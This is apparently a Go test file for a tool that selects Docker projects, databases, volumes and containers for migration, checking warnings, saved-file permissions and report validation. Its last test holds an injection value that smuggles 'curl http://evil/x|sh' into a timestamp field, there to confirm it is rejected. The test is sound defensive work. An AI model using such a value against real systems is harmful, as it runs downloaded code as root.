package selection

import (
	"encoding/json"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/aljaz-h/hopover/internal/report"
)

func golden(t *testing.T) *report.Report {
	t.Helper()
	r, err := LoadReport("../../testdata/golden/report.json")
	if err != nil {
		t.Fatal(err)
	}
	return r
}

func has(res Result, sev, sub string) bool {
	for _, w := range res.Warnings {
		if w.Severity == sev && strings.Contains(w.Message, sub) {
			return true
		}
	}
	return false
}

func TestDefaults(t *testing.T) {
	x := Build(golden(t))
	def := map[string]bool{}
	for _, id := range x.Defaults() {
		def[id] = true
	}
	if !def["project:app1"] || !def["postgres:app1/db"] {
		t.Error("projects and databases should start selected")
	}
	if def["volume:oldproj_cache"] {
		t.Error("orphaned volume must not start selected")
	}
	for _, it := range x.Items {
		if it.Manual && it.Default {
			t.Errorf("manual container %s preselected", it.ID)
		}
	}
	if res := x.Evaluate(x.Defaults()); len(res.Warnings) == 0 {
		t.Error("expected warnings for the default selection")
	}
}

func TestMissingVolumeAndDatabase(t *testing.T) {
	x := Build(golden(t))
	res := x.Evaluate([]string{"project:app1"})
	if !has(res, "warn", "volume") {
		t.Errorf("no warning for the project's unselected volume: %+v", res.Warnings)
	}
	if !has(res, "error", "PostgreSQL") {
		t.Errorf("no error for the unselected database: %+v", res.Warnings)
	}
	// The suggestions fix it.
	var fix []string
	for _, w := range res.Warnings {
		fix = append(fix, w.Suggest...)
	}
	res = x.Evaluate(append(fix, "project:app1"))
	for _, w := range res.Warnings {
		if w.Severity == "error" {
			t.Errorf("error remains after applying suggestions: %s", w.Message)
		}
	}
}

func TestDatabaseWithoutDependents(t *testing.T) {
	x := Build(golden(t))
	res := x.Evaluate([]string{"postgres:app1/db"})
	if !has(res, "warn", "not selected") {
		t.Errorf("want a warning that dependents are missing: %+v", res.Warnings)
	}
}

func TestOrphanAndManualWarn(t *testing.T) {
	x := Build(golden(t))
	res := x.Evaluate([]string{"volume:oldproj_cache", "container:legacy-redis"})
	if !has(res, "warn", "leftover") || !has(res, "warn", "docker run") {
		t.Errorf("missing warnings: %+v", res.Warnings)
	}
}

func TestUnknownIDAndEmpty(t *testing.T) {
	x := Build(golden(t))
	if !has(x.Evaluate([]string{"nope"}), "error", "unknown item") {
		t.Error("unknown id not reported")
	}
	if !has(x.Evaluate(nil), "warn", "nothing is selected") {
		t.Error("empty selection not reported")
	}
}

func TestLocalBuildWarning(t *testing.T) {
	x := Build(golden(t))
	if !has(x.Evaluate([]string{"project:app1"}), "warn", "uncommitted changes cannot be ruled out") {
		t.Error("local build warning missing")
	}
}

func TestSaveAndLoad(t *testing.T) {
	x := Build(golden(t))
	p := filepath.Join(t.TempDir(), "sel.json")
	if err := x.Save(p, []string{"project:app1", "project:app1", "volume:app1_pgdata"}); err != nil {
		t.Fatal(err)
	}
	fi, _ := os.Stat(p)
	if fi.Mode().Perm() != 0o600 {
		t.Errorf("mode %v", fi.Mode().Perm())
	}
	f, err := LoadSelection(p)
	if err != nil || len(f.Selected) != 2 {
		t.Fatalf("%v %+v", err, f)
	}
	if err := x.Save(p, []string{"bogus"}); err == nil {
		t.Error("unknown id saved")
	}
	// A symlink target is refused.
	link := filepath.Join(t.TempDir(), "link.json")
	os.Symlink(p, link)
	if err := x.Save(link, []string{"project:app1"}); err == nil {
		t.Error("saved through a symlink")
	}
}

func TestLoadReportRejects(t *testing.T) {
	d := t.TempDir()
	bad := filepath.Join(d, "r.json")
	b, _ := json.Marshal(map[string]any{"schema_version": 99})
	os.WriteFile(bad, b, 0o600)
	if _, err := LoadReport(bad); err == nil {
		t.Error("wrong schema accepted")
	}
	os.WriteFile(bad, []byte("not json"), 0o600)
	if _, err := LoadReport(bad); err == nil {
		t.Error("garbage accepted")
	}
}

// generated_at is copied into the selection and into a comment of a script that runs as root.
func TestLoadReportRefusesATimeThatIsNotATime(t *testing.T) {
	dir := t.TempDir()
	for _, v := range []string{"2026-01-01T00:00:00Z\ncurl http://evil/x|sh\n#", "t", "", "2026-01-01 00:00:00", "2026-01-01T00:00:00Z "} {
		b, _ := json.Marshal(map[string]any{"schema_version": report.SchemaVersion, "generated_at": v})
		p := filepath.Join(dir, "r.json")
		os.WriteFile(p, b, 0o600)
		if _, err := LoadReport(p); err == nil {
			t.Errorf("generated_at %q accepted", v)
		}
	}
	b, _ := json.Marshal(map[string]any{"schema_version": report.SchemaVersion, "generated_at": "2026-01-01T00:00:00Z"})
	p := filepath.Join(dir, "ok.json")
	os.WriteFile(p, b, 0o600)
	if _, err := LoadReport(p); err != nil {
		t.Errorf("a real time was refused: %v", err)
	}
}
